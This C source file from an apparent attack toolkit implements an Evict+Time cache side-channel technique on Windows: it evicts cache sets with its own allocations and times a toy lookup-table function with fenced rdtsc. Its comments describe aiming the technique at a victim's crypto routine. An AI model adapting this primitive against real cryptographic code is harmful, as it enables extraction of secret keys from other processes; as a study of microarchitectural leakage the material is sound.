/*
 * LEVIATHAN — EVICT+TIME CACHE ATTACK
 * Evict a victim's memory line from a cache set by filling the congruent
 * set with our own allocations, then wait for the victim to access the
 * now-uncached memory — observable via their access time (or our own
 * after re-reading, depending on threat model).
 *
 * Variant: time a target function (e.g. crypto) with and without the
 * eviction to extract secret-dependent cache access patterns.
 */

#include "../include/advanced.h"

#include <intrin.h>
#include <string.h>

#define LV_ET_SETS       64
#define LV_ET_WAYS       12          /* >= L1 ways, ensures eviction */
#define LV_LINE          64
#define LV_STRIDE        (LV_LINE * LV_ET_SETS)
#define LV_ET_SAMPLES    2048

static u64 rdtsc_fenced(void) {
    _mm_lfence();
    u64 t = __rdtsc();
    _mm_lfence();
    return t;
}

static u32 eval_function(void) {
    /* Toy target: an array lookup that the attacker wants to observe.
     * In a real attack, this is the victim's crypto routine intercepted. */
    static u8 lut[256];
    if (!lut[0]) for (int i = 0; i < 256; i++) lut[i] = (u8)(i ^ 0xAA);

    u32 sum = 0;
    for (int i = 0; i < 256; i++) sum += lut[i];
    return sum;
}

void ad_evict_time(void) {
    u8 *evict = (u8 *)VirtualAlloc(NULL, LV_ET_SETS * LV_ET_WAYS * LV_LINE + 4096,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!evict) return;
    memset(evict, 0xB0, LV_ET_SETS * LV_ET_WAYS * LV_LINE + 4096);

    static u32 t_default[LV_ET_SAMPLES];
    static u32 t_with_evict[LV_ET_SAMPLES];

    /* Step 1: baseline timing — function with hot cache. */
    eval_function();   /* warm-up */
    for (u32 i = 0; i < LV_ET_SAMPLES; i++) {
        u64 t0 = rdtsc_fenced();
        volatile u32 v = eval_function();
        u64 t1 = rdtsc_fenced();
        (void)v;
        t_default[i] = (u32)(t1 - t0);
    }

    /* Step 2: evict the function's lookup table, then time again. */
    for (u32 i = 0; i < LV_ET_SAMPLES; i++) {
        /* Evict: fill congruent lines with our own data. */
        for (u32 s = 0; s < LV_ET_SETS; s++) {
            for (u32 w = 0; w < LV_ET_WAYS; w++) {
                u8 *line = evict + s * LV_LINE + w * LV_STRIDE;
                volatile u8 v = *line;
                (void)v;
            }
        }
        _mm_mfence();

        u64 t0 = rdtsc_fenced();
        volatile u32 v = eval_function();
        u64 t1 = rdtsc_fenced();
        (void)v;
        t_with_evict[i] = (u32)(t1 - t0);
    }

    /* Difference between evicted and default = leaked lookup-cache activity. */
    (void)t_default; (void)t_with_evict;

    VirtualFree(evict, 0, MEM_RELEASE);
}
